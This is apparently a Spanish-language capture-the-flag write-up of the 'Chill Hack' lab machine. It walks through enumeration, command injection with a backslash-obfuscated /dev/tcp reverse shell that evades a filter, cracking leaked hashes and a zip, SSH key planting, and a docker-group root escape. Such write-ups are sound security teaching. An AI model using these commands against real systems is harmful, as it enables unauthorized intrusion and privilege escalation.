### 1. Enumeración

#### Escaneo de puertos

Empezamos usando mi herramienta **Scapot** para enumerar los puertos abiertos en la máquina objetivo.

```
scapot -t 10.67.181.47 -m full -b --threads 1000
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill.png" style="max-width:100%; border-radius:8px;">

Se identificaron tres puertos abiertos:

| Puerto | Servicio | Versión |
|---|---|---|
| 21 | FTP | vsFTPd 3.0.5 |
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 80 | HTTP | Apache 2.4.41 (Ubuntu) |

A continuación ejecutamos los scripts NSE de Nmap para una enumeración más profunda:

```
sudo nmap -Pn -n -p22,21,80 -sVC --min-rate 5000 -sS 10.67.181.47 -vvv
```

```
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 1001     1001           90 Oct 03  2020 note.txt
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Game Info
```

Lo más relevante es el **acceso anónimo por FTP**, que expone un archivo `note.txt`.

#### Enumeración de FTP

Nos conectamos de forma anónima y descargamos `note.txt`:

```
ftp 10.67.181.47
ftp> get note.txt
```

El archivo contenía el siguiente mensaje:

> *"Anurodh told me that there is some filtering on strings being put in the command."* — Apaar

Esto revela dos posibles usuarios (**Anurodh** y **Apaar**) y sugiere una vulnerabilidad de **inyección de comandos** con algún filtrado de entrada.

#### Enumeración HTTP

Enumeramos la aplicación web del puerto 80 buscando la inyección de comandos que sugería la nota:

```
ffuf -ic -c -w /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt:FUZZ -u http://10.67.181.47/FUZZ
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill2.png" style="max-width:100%; border-radius:8px;">

Descubrimos un directorio `/secret` que reveló una vulnerabilidad de **inyección de comandos**.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill3.png" style="max-width:100%; border-radius:8px;">

### 2. Explotación

#### Reverse Shell

El primer payload de reverse shell falló: la aplicación tiene filtrado de entrada (un WAF/blacklist) que lo bloquea, coincidiendo con el aviso del `note.txt`.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill4.png" style="max-width:100%; border-radius:8px;">

Evadimos el filtro **ofuscando** la palabra `bash` con barras invertidas entre cada carácter:

```bash
b\a\s\h -c 'exec b\a\s\h -i &>/dev/tcp/192.168.146.86/1234 <&1'
```

El filtrado se basa en firmas y no en comportamiento, por lo que esto lo evade y obtenemos una shell.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill5.png" style="max-width:100%; border-radius:8px;">

### 3. Post-explotación

#### Enumeración del objetivo

Al ejecutar `ss -tulnp` descubrimos un servicio interno escuchando en `127.0.0.1:9001`, no accesible desde fuera:

<img src="/budahacksecurity/uploads/md_images/chillhack/chill8.png" style="max-width:100%; border-radius:8px;">

Más adelante usaremos reenvío de puertos local por SSH (`-L 9001:127.0.0.1:9001`) para tunelizar este servicio interno hacia nuestra máquina.

Inspeccionando los archivos fuente de la web, encontramos credenciales de base de datos hardcodeadas en `/var/www/files/index.php`:

```php
$con = new PDO("mysql:dbname=webportal;host=localhost","root","!@m+her00+@db");
```

Con ellas nos conectamos a MySQL:

```bash
mysql -u root -p
```

Dentro de la base de datos `webportal` encontramos una tabla `users` con dos hashes MD5:

| ID | Usuario | Hash (MD5) |
|---|---|---|
| 1 | Aurick (Anurodh) | `7e53614ced3640d5de23f111806cc4fd` |
| 2 | cullapaar (Apaar) | `686216240e5af30df0501e53c789a649` |

<img src="/budahacksecurity/uploads/md_images/chillhack/chill6.png" style="max-width:100%; border-radius:8px;">

CrackStation los crackeó al instante:

| Usuario | Contraseña |
|---|---|
| Aurick (Anurodh) | `masterpassword` |
| cullapaar (Apaar) | `dontaskdonttell` |

#### Movimiento a apaar

Ejecutando `sudo -l` como **www-data** vemos que podemos ejecutar un script como **apaar** sin contraseña:

```
(apaar : ALL) NOPASSWD: /home/apaar/.helpline.sh
```

El script ejecuta la variable `$msg` directamente como comando del sistema:

```bash
#!/bin/bash
read -p "Enter the person whom you want to talk with: " person
read -p "Hello user! I am $person, Please enter your message: " msg
$msg 2>/dev/null
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill7.png" style="max-width:100%; border-radius:8px;">

Lo aprovechamos para escribir nuestra clave pública SSH en el `authorized_keys` de apaar:

```bash
ssh-keygen -f apaar
echo "ssh-ed25519 AAAA... bda@archlinux" > /home/apaar/.ssh/authorized_keys
```

Luego nos conectamos como apaar, tunelizando el puerto interno 9001:

```bash
ssh -L 9001:127.0.0.1:9001 -i apaar apaar@10.64.147.121
```

Accediendo al servicio tunelizado en `http://127.0.0.1:9001/hacker.php` encontramos la pista:

> *"You have reached this far. Look in the dark! You will find your answer."*

#### Movimiento a anurodh

Descargamos la imagen de la página y la inspeccionamos con **steghide**:

```bash
steghide info hacker-with-laptop_23-2147985341.jpg
```

Hay un archivo `backup.zip` embebido. `stegseek` descubre que la passphrase está vacía, así que lo extraemos con contraseña vacía:

```bash
steghide extract -sf hacker-with-laptop_23-2147985341.jpg -p ""
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill10.png" style="max-width:100%; border-radius:8px;">

El zip está protegido con contraseña; la crackeamos con `zip2john` + John:

```bash
zip2john backup.zip > /tmp/hash.txt
john hash.txt --wordlist=/usr/share/dict/rockyou.txt
```

La contraseña es `pass1word`. Dentro, `source_code.php` revela una contraseña de administrador comparada en Base64:

```php
if(base64_encode($password) == "IWQwbnRLbjB3bVlwQHNzdzByZA==")
```

Decodificándola:

```bash
echo "IWQwbnRLbjB3bVlwQHNzdzByZA==" | base64 -d
```

Obtenemos la contraseña `!d0ntKn0wmYp@ssw0rd` para **Anurodh**.

#### Escalada a root

Como **Anurodh**, `id` revela que pertenece al grupo **docker**:

```bash
id
uid=1002(anurodh) gid=1002(anurodh) groups=1002(anurodh),999(docker)
```

<img src="/budahacksecurity/uploads/md_images/chillhack/chill11.png" style="max-width:100%; border-radius:8px;">

Es un vector de escalada de privilegios muy conocido. Montamos el sistema de archivos del host dentro de un contenedor Alpine y obtenemos una shell de root:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/bash
```

Esto nos dio una shell como **root** en la máquina anfitriona, completando la máquina Chill Hack.

<img src="/budahacksecurity/uploads/md_images/chillhack/chill12.png" style="max-width:100%; border-radius:8px;">
